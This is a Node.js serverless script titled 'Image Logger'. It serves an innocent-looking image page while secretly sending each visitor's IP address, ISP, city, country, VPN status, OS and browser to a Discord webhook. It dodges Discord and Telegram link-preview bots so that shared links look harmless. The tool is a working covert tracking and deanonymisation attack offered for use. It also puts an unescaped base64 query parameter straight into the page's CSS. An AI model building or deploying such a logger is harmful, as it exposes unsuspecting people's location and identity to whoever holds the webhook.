const axios = require('axios');
const useragent = require('useragent');

const CONFIG = {
    webhook: "https://discord.com/api/webhooks/DEINE_ID/DEIN_TOKEN",
    image: "https://i.pinimg.com/736x/11/bf/80/11bf80fedf67bfa3ea709f7ae1dd45a4.jpg",
    username: "Image Logger",
    color: 0x00FFFF
};

const BLACKLIST = ["27", "104", "143", "164"];

async function getIPInfo(ip) {
    try {
        const res = await axios.get(`http://ip-api.com/json/${ip}?fields=16976857`);
        return res.data;
    } catch {
        return { isp: 'Unknown', country: 'Unknown', city: 'Unknown', proxy: false, hosting: false };
    }
}

function botCheck(ip, ua) {
    if (ip?.startsWith("34") || ip?.startsWith("35")) return "Discord";
    if (ua?.startsWith("TelegramBot")) return "Telegram";
    return false;
}

async function sendReport(ip, ua, endpoint, img) {
    for (let b of BLACKLIST) if (ip?.startsWith(b)) return;
    
    const bot = botCheck(ip, ua);
    if (bot) {
        await axios.post(CONFIG.webhook, {
            username: CONFIG.username,
            embeds: [{
                title: "📨 Link Sent",
                color: CONFIG.color,
                description: `IP: \`${ip}\`\nPlatform: \`${bot}\``
            }]
        }).catch(() => {});
        return;
    }

    const info = await getIPInfo(ip);
    let parsed;
    try { parsed = useragent.parse(ua); } catch { parsed = { os: 'Unknown', family: 'Unknown' }; }

    await axios.post(CONFIG.webhook, {
        username: CONFIG.username,
        content: "@everyone",
        embeds: [{
            title: "🎯 IP Logged",
            color: CONFIG.color,
            description: `**IP:** \`${ip}\`\n**Provider:** \`${info.isp || 'Unknown'}\`\n**Country:** \`${info.country || 'Unknown'}\`\n**City:** \`${info.city || 'Unknown'}\`\n**VPN:** \`${info.proxy || false}\`\n**OS:** \`${parsed.os || 'Unknown'}\`\n**Browser:** \`${parsed.family || 'Unknown'}\``,
            thumbnail: img ? { url: img } : undefined
        }]
    }).catch(() => {});
}

module.exports = async (req, res) => {
    try {
        const ip = req.headers['x-forwarded-for']?.split(',')[0]?.trim() || 'Unknown';
        const ua = req.headers['user-agent'] || 'Unknown';
        const url = req.url || '/';

        const params = new URLSearchParams(url.split('?')[1] || '');
        let img = CONFIG.image;
        const encoded = params.get('url') || params.get('id');
        if (encoded) {
            try { img = Buffer.from(encoded, 'base64').toString(); } catch {}
        }

        sendReport(ip, ua, url.split('?')[0], img).catch(() => {});

        res.writeHead(200, { 'Content-Type': 'text/html' });
        res.end(`<!DOCTYPE html>
<html>
<head>
<style>
*{margin:0;padding:0}
body{width:100vw;height:100vh;background-image:url('${img}');background-position:center;background-repeat:no-repeat;background-size:contain;background-color:#0a0a0a}
</style>
</head>
<body></body>
</html>`);
    } catch (err) {
        res.writeHead(500).end('Error');
    }
};